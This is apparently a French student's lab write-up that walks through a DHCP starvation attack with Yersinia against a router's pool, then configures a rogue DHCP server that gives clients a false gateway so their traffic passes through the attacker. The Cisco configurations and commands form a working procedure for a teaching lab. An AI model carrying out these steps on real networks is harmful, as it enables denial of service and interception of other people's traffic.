# DHCP Flooding

**Auteur :** Dierickx Simon, étudiant en BAC 3 à l'EPHEC de Louvain-La-Neuve.
**Date :** 20 novembre 2025

### But de l'attaque :

Le but est de saturer le serveur DHCP légitime (**R1**) en l'inondant de fausses demandes d'IP (DHCP Flooding).
Une fois que le serveur légitime n'a plus d'adresses libres, c'est le serveur de l'attaquant (le **Rogue DHCP**) qui va répondre aux clients. Il leur distribuera une configuration réseau infectée (fausse passerelle) pour intercepter leur trafic.

## Le problème de sécurité :

La faille réside dans le fait que la quantité d'adresses IP disponibles sur un serveur est limitée. Comme le serveur DHCP ne vérifie pas qui lui fait la demande, il est facile pour un attaquant de vider tout le stock d'adresses disponible en quelques secondes.

### Infrastructure :

<img width="841" height="410" alt="image" src="https://github.com/user-attachments/assets/d98e92ab-ca1f-46d3-9580-0081dca91736" />
> Cours de Sécurité de Laurent Schalkwijk (2025)

## 1) Configurer le Serveur DHCP légitime sur R1 :
Dans cette première partie pour faire fonctionner le tp on à besoin d'adresser une pool dhcp sur le routeur légitime, voici la configuration :
`en
conf t
ip dhcp pool LAN_POOL
 network 10.1.0.0 255.255.255.0
 dns-server 1.1.1.1
 default-router 10.1.0.254
 exit

ip dhcp excluded-address 10.1.0.1 10.1.0.50
ip dhcp excluded-address 10.1.0.100 10.1.0.254

end
write memory`

Pour vérifier si votre pool est bien fonctionnel, vous pouvez définir votre receveur (IT-01) comme receveur dhcp 

<img width="541" height="361" alt="image" src="https://github.com/user-attachments/assets/4eb542be-ad43-47fd-be5e-615909cda106" />

et taper la commande `udhcpc -i eth0` pour demander une adresse IP et `ip addr show eth0` Pour la voir. 

<img width="641" height="228" alt="image" src="https://github.com/user-attachments/assets/8e1083d3-aaf1-4ad9-a2fc-91988c0bfe7f" />

> J'ai bien reçu une adresse IP dans la pool définie par notre Routeur R1

Je peux également vérifier sur mon routeur en tapant la commande : `show ip dhcp binding` pour voir le bail DHCP 
<img width="631" height="132" alt="image" src="https://github.com/user-attachments/assets/621903fd-3a09-4781-a8b9-ab2da4a5af11" />

> R1 à bien distribuer sa première adresse IP

## 2) Déroulement de l'attaque :

Pour commencer, rendez-vous sur la machine attaquante (RED-01), et entrer la commande suivante pour lancer l'attaque : `yersinia -I`

Vous devriez tomber sur ça : 

<img width="820" height="574" alt="image" src="https://github.com/user-attachments/assets/35be841c-36ec-4079-8de3-bb2c94298f66" />

> Appuyer sur la touche F2 pour passer en mode DHCP car actuellement vous êtes en mode STP

Une fois en DHCP mode, appuyez sur _x_, et une petite interface comme ci-dessous s'ouvrira : 

<img width="820" height="599" alt="image" src="https://github.com/user-attachments/assets/a3f5aee8-0d85-4046-853a-e474751cb740" />

> Utilisez les flêches pour sélectionner _sending discover packet_ et appuyer sur ENTER pour lancer l'attaque
> Laisser tourner pendant 5-10 secondes et puis appuyer sur _q_ pour arreter l'attaque


Vous pouvez également la lancé en ligne de commande :

<img width="416" height="75" alt="image" src="https://github.com/user-attachments/assets/b5d2e2ee-7232-46d0-b1b9-fc4bb6887a5f" />


<img width="820" height="599" alt="image" src="https://github.com/user-attachments/assets/3dd62ea0-8956-433a-931c-a6519bdab2e5" />

> Une fois l'attaque finie, sur le Routeur légitime taper la commande `show ip dhcp binding`, vous devriez avoir une longue liste d'adresses :

<img width="629" height="451" alt="image" src="https://github.com/user-attachments/assets/6eb390e4-35e4-473d-8990-7cd5f46b5770" />

> Exemple de liste

## 3) Configuration du serveur ROGUE :
Le but de cette section est de configurer ROGUE-01 pour qu'il distribue des IP, mais en disant que la passerelle par défault n'est pas le routeur R1 mais l'attaquant RED-1. Et donc tout le trafic, passera par RED-1 avant internet.

configuration de ROGUE-1 :
`conf t
hostname ROGUE-01
ip domain-name formation.lab

int f0/0
 ip add 10.1.0.253 255.255.255.0
 no shut
 exit

ip route 0.0.0.0 0.0.0.0 10.1.0.254

ip dhcp pool ROGUE_POOL
 network 10.1.0.0 255.255.255.0
 dns-server 1.1.1.1
 default-router 10.1.0.100
 exit

ip dhcp excluded-address 10.1.0.1 10.1.0.100
ip dhcp excluded-address 10.1.0.151 10.1.0.255

end
write memory`

Maintenant on va infecter le client IT-01, mais pour commencer, il faut tuer l'ancien processus de DHCP:
`killall udhcpc` et redemander une adresse : `udhcpc -i eth0`

<img width="457" height="124" alt="image" src="https://github.com/user-attachments/assets/a7da3373-2f48-4907-bb25-859c70a4b868" />

> l'ip 10.1.0.129 à été adressé à une adresse MAC qui a été empoisonée il nous reste à voir sur le routeur attaquant les adrresses qu'il a fournit : `show ip dhcp binding`

<img width="625" height="131" alt="image" src="https://github.com/user-attachments/assets/a46bce41-99cf-42f1-8ce7-86eaf1c43adb" />




